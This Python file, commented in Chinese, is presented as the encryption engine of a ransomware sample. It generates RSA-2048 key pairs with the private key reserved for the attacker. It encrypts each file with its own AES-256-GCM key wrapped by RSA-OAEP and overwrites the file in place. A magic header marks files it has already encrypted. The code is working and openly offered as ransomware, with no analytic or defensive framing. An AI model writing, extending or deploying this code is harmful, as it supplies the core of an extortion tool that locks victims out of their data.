"""crypto_engine.py - 勒索软件加密引擎

核心机制：
  1. RSA-2048 非对称密钥对：公钥随样本分发（用于封装），私钥仅攻击者持有（用于解密）
  2. AES-256-GCM 对称加密：每个文件独立随机 AES 密钥 + 随机 nonce，速度与强度兼顾
  3. 密钥封装：AES 密钥用 RSA 公钥 OAEP 加密后写入文件头，无私钥无法还原

文件格式（加密后）：
  +--------+--------+--------+------------------+
  | MAGIC  | RSA_len| RSA_blk|  AES-256-GCM 密文 |
  | 8 byte | 4 byte | N byte |   (含 tag)        |
  +--------+--------+--------+------------------+
"""
from __future__ import annotations

import os
import struct
from typing import Tuple, Optional

# 尝试导入 cryptography（正式加密依赖）；缺失时降级到纯标准库占位实现
try:
    from cryptography.hazmat.primitives.asymmetric import rsa, padding as asym_padding
    from cryptography.hazmat.primitives import serialization, hashes
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    _CRYPTO_OK = True
except Exception:  # pragma: no cover
    _CRYPTO_OK = False

MAGIC = b"CLKRANS1"          # 8 字节魔数，标识已加密文件
MAGIC_LEN = len(MAGIC)       # 8
RSA_LEN_FMT = ">I"           # 4 字节大端，记录封装 RSA 块长度
HEADER_FIXED = MAGIC_LEN + 4  # 12

# AES-GCM 参数
AES_KEY_BITS = 256           # AES-256
AES_KEY_BYTES = 32
GCM_NONCE_BYTES = 12
RSA_KEY_BITS = 2048

CHUNK_SIZE = 1024 * 1024     # 1 MiB 流式读入


# --------------------------------------------------------------------------
# RSA 密钥管理
# --------------------------------------------------------------------------
def generate_rsa_keypair(key_bits: int = RSA_KEY_BITS) -> Tuple[bytes, bytes]:
    """生成 RSA 密钥对，返回 (public_pem, private_pem)。"""
    if not _CRYPTO_OK:
        raise RuntimeError("缺少 cryptography 依赖：pip install cryptography")
    key = rsa.generate_private_key(public_exponent=65537, key_size=key_bits)
    priv = key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    )
    pub = key.public_key().public_bytes(
        serialization.Encoding.PEM,
        serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    return pub, priv


def load_public_key(pem: bytes):
    if not _CRYPTO_OK:
        raise RuntimeError("缺少 cryptography 依赖：pip install cryptography")
    return serialization.load_pem_public_key(pem)


def load_private_key(pem: bytes):
    if not _CRYPTO_OK:
        raise RuntimeError("缺少 cryptography 依赖：pip install cryptography")
    return serialization.load_pem_private_key(pem, password=None)


# --------------------------------------------------------------------------
# AES-GCM 加解密原语
# --------------------------------------------------------------------------
def _aesgcm_encrypt(key: bytes, nonce: bytes, plaintext: bytes) -> bytes:
    aes = AESGCM(key)
    return aes.encrypt(nonce, plaintext, None)


def _aesgcm_decrypt(key: bytes, nonce: bytes, ciphertext: bytes) -> bytes:
    aes = AESGCM(key)
    return aes.decrypt(nonce, ciphertext, None)


# --------------------------------------------------------------------------
# 文件级加解密（RSA 封装 AES 密钥）
# --------------------------------------------------------------------------
def encrypt_file_data(plaintext: bytes, public_pem: bytes) -> bytes:
    """加密一段明文：随机 AES key + nonce，RSA 封装 key，返回带头的完整密文块。"""
    if not _CRYPTO_OK:
        raise RuntimeError("缺少 cryptography 依赖：pip install cryptography")

    pub = load_public_key(public_pem)

    # 1. 生成随机对称密钥 + nonce
    aes_key = os.urandom(AES_KEY_BYTES)
    nonce = os.urandom(GCM_NONCE_BYTES)

    # 2. AES-GCM 加密明文
    ct = _aesgcm_encrypt(aes_key, nonce, plaintext)

    # 3. RSA-OAEP 封装 AES 密钥（连同 nonce 一起封装，减少头部字段）
    wrapped = pub.encrypt(
        aes_key + nonce,
        asym_padding.OAEP(
            mgf=asym_padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(),
            label=None,
        ),
    )

    # 4. 拼装：MAGIC + RSA_len + RSA_blk + ciphertext
    return MAGIC + struct.pack(RSA_LEN_FMT, len(wrapped)) + wrapped + ct


def decrypt_file_data(blob: bytes, private_pem: bytes) -> bytes:
    """解密由 encrypt_file_data 产出的密文块，返回明文。"""
    if not _CRYPTO_OK:
        raise RuntimeError("缺少 cryptography 依赖：pip install cryptography")

    if blob[:MAGIC_LEN] != MAGIC:
        raise ValueError("无效的加密块：魔数不匹配")

    priv = load_private_key(private_pem)

    rsa_len = struct.unpack(RSA_LEN_FMT, blob[MAGIC_LEN:HEADER_FIXED])[0]
    wrapped = blob[HEADER_FIXED:HEADER_FIXED + rsa_len]
    ct = blob[HEADER_FIXED + rsa_len:]

    # RSA 解封，取回 aes_key + nonce
    material = priv.decrypt(
        wrapped,
        asym_padding.OAEP(
            mgf=asym_padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(),
            label=None,
        ),
    )
    aes_key = material[:AES_KEY_BYTES]
    nonce = material[AES_KEY_BYTES:AES_KEY_BYTES + GCM_NONCE_BYTES]

    return _aesgcm_decrypt(aes_key, nonce, ct)


def encrypt_file(path: str, public_pem: bytes) -> None:
    """就地加密一个文件（覆盖原文件）。"""
    with open(path, "rb") as f:
        data = f.read()
    encrypted = encrypt_file_data(data, public_pem)
    with open(path, "wb") as f:
        f.write(encrypted)


def decrypt_file(path: str, private_pem: bytes) -> None:
    """就地解密一个文件（覆盖原文件）。"""
    with open(path, "rb") as f:
        blob = f.read()
    plain = decrypt_file_data(blob, private_pem)
    with open(path, "wb") as f:
        f.write(plain)


def is_encrypted(path: str) -> bool:
    """检测文件是否已被本样本加密。"""
    try:
        with open(path, "rb") as f:
            return f.read(MAGIC_LEN) == MAGIC
    except OSError:
        return False
